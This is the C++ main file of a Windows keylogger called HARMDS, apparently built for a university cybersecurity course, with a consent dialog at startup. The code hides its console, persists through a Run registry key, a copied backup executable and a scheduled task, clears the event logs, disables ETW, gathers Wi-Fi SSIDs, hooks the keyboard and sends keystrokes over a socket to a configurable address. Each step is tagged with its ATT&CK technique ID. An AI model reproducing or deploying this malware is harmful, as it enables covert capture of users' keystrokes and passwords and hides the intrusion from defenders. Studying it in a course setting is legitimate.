#include <Windows.h>
#include <thread>
#include <iostream>
#include "./defenseEvasion/evade.h"
#include "./network/buffered_sender.h"
#include "./network/winsockClient.h"
#include "./persistence/persist.h"
#include "./etw/session.h"
#include "./network/tcp.h"
#include "./sharedInfo/sharedStructs.h"
#include "./keyboardListenerMabobberMadoodle/qwerty.h"

BOOL disclaimer() {
	int alert = MessageBoxW(NULL, L"This project was developed for the CYBER 344 BYU course and it is for educational use only. This project is not intended to be used for malicious purposes and the creators assumer no responsibilities for any damages or incidents that occur. By clicking 'yes' you agree with this statement and allow the program to run on this device. If 'no' is selected the program will terminate.", L"DISCLAIMER", MB_YESNO | MB_ICONWARNING | MB_TOPMOST);
	if (alert == IDNO) {
		MessageBoxW(NULL, L"Understood. The request will be honored.", L"HARMDS TERMINATE", MB_OK);
		return FALSE;
	}
	return TRUE;
}

int main(int argc, char* argv[]) {

	////////////////////////////
	//  Start the Keylogger   //
	////////////////////////////

	if (argc > 1) { // If the program is run with the -keylogger argument, it will run the keylogger function instead of the main function
		FreeConsole();
		InstallHook();
		return 0;
	}
	////////////////////////////
	// Setting up the program //
	////////////////////////////

	// Sets a mutex so only one instance of HARMDS can run on a system
	HANDLE hMutex = CreateMutexW(NULL, FALSE, L"Global\\LANMAN_ETW_Tracer");
	DWORD mutexError = GetLastError();

	if (hMutex == NULL) {return 1;}
	if (GetLastError() == ERROR_ALREADY_EXISTS) {
		OutputDebugStringW(L"[KD - HARMDS] Failed to create application mutex.");
		CloseHandle(hMutex);
		return 0;
	}

	// Backgrounds the terminal screen so it is less visible to a user
	FreeConsole(); 
	OutputDebugStringW(L"[KD - HARMDS] Console is hidden from the user (T1564.003)\n");

	////////////////////////
	// Disclaimer message //
	////////////////////////

	// Shows disclaimer and user chooses to agree or not
	BOOL result = 0;
	std::thread disclaim([&result]{ result = disclaimer(); });
	OutputDebugStringW(L"[KD - HARMDS] Disclaimer message is shown\n");
	disclaim.join();
	if (result == FALSE) {
		OutputDebugStringW(L"[KD - HARMDS] User did not agree to run the program\n");
		return 0;
	}
	OutputDebugStringW(L"[KD - HARMDS] User did agree to run the program... Beginning the fun part!\n");

	//////////////////////////////
	// Program startup sequence //
	//////////////////////////////

	// Define exfil IP and port
	internetAddress = L"127.0.0.1";
	portNumber = 4444;

	// Start persistence
	OutputDebugStringW(L"[KD - HARMDS] Begining persistence mechanisims\n");

	wchar_t exeBuffer[MAX_PATH];
	GetModuleFileNameW(nullptr, exeBuffer, MAX_PATH);
	std::wstring primaryPath = exeBuffer;

	// Adds registry keys
	std::wstring backupPath = L"C:\\Windows\\cmdBackup\\Harmds.exe";
	std::wstring runKeyPath = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";

	persistence harmds(HKEY_LOCAL_MACHINE, runKeyPath);
	if (harmds.createKeyIfMissing()) {
		harmds.ensurePersistence(L"Harmds", primaryPath);
	}

	OutputDebugStringW(L"[KD - HARMDS] Reg keys added (T1547.001)\n");

	persistence::copyToBackup(primaryPath, L"C:\\Windows\\cmdBackup");
	persistence::registerWatchdogTask(primaryPath, backupPath);

	OutputDebugStringW(L"[KD - HARMDS] Scheduled task created (T1053.005)\n");

	// Clears EventViewer
	eventWipe();

	// ETW time - grabs information about connected wireless networks
	OutputDebugStringW(L"[KD - HARMDS] Beginning the ETW session to grab network SSIDs (T1218)");
	std::thread etwThread;
	etwThread = std::thread(StartEtwSession);
	Sleep(500);

	// Setting up the keylog exfil 
	if (!InitializeWinsockClient(internetAddress, portNumber)) {
		OutputDebugStringW(L"Failed to initialize Winsock client");
	}

	// Modifying ETW
	disableETW();

	// Keylog Time - grabs user's keyboard input
	BufferedSender sender(1024, 50000);
	sender.StartAutoFlush(50);
	if (!SendWinsockData("STARTING HARMDS CONNECTION!\n")) {
		OutputDebugStringW(L"[KD - HARMDS] HARMDS connection failed");
	}
	OutputDebugStringW(L"[KD - HARMDS] Attempting to exfil keystrokes via WinSock to an IP (T1048.003)\n");

	std::thread keyThread;
	keyThread = std::thread(InstallHook);

	// Wait
	Sleep(200500);
	SendWinsockData("Exfil sequence completed!\n");
	sender.StopAutoFlush();
	sender.FlushRemaining();
	CloseWinsockClient();

	OutputDebugStringW(L"[KD - HARMDS] Exfil sequence completed\n");

	///////////////////////
	// Shutdown sequence //
	///////////////////////

	// Shutdown sequence
	StopEtwSession();
	OutputDebugStringW(L"[KD - HARMDS] Stoped SSID grab\n");
	CloseHandle(hMutex);
	OutputDebugStringW(L"[KD - HARMDS] Closing application mutex\n");
	OutputDebugStringW(L"[KD - HARMDS] Program is terminating\n");
	TerminateProcess(GetCurrentProcess(), 0);
	// No work. Threads hangs
	// if (etwThread.joinable()) { etwThread.detach(); }
	// if (keyThread.joinable()) { keyThread.join(); }

	// redundant
	return 0;
}

